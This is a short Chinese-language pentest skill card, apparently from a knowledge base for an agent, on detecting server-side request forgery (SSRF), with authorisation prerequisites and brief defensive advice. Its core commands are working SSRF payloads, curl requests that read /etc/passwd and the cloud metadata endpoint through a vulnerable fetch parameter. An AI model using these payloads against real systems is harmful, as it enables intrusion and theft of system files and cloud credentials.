---
title: "SSRF：服务端请求伪造"
severity: high
product: ""
versions: ""
ports: ""
keywords: "ssrf,服务端请求伪造,next-gen,appsec,ssrf-detect,md,服务端请求伪造｜web应用安全·发现阶段｜ssrf,——,发现与判定要点"
entry: "- 探测输出覆盖全部入口点，未发现处也记录『已检查』"
verified: false
sources: "HACKSEEK · next-gen/appsec/ssrf-detect.md"
---

# SSRF：服务端请求伪造

> 域：Web应用安全 · 阶段：发现 · 难度：入门
> 定位：SSRF：服务端请求伪造 —— 发现与判定要点

## 目标与场景
让服务端替你发请求：内网探测、元数据、内部服务直通的万能钥匙。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
# 可注入 URL 的功能点清单（导入/预览/回调/webhook）
# 协议探测：http/file/gopher/dict
curl -s "http://target/fetch?url=file:///etc/passwd"
curl -s "http://target/fetch?url=http://169.254.169.254/latest/meta-data/"
```

## 验证方法
- 探测输出覆盖全部入口点，未发现处也记录『已检查』

## 常见失败与修正
- 编码/引号问题：Windows 命令注意单引号路径与 -gt/-eq 比较
- 网络受限：先探测出网与 DNS，再判断是否需要代理

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：ssrf
- 用 skill_search 检索：web
- 用 skill_search 检索：检测
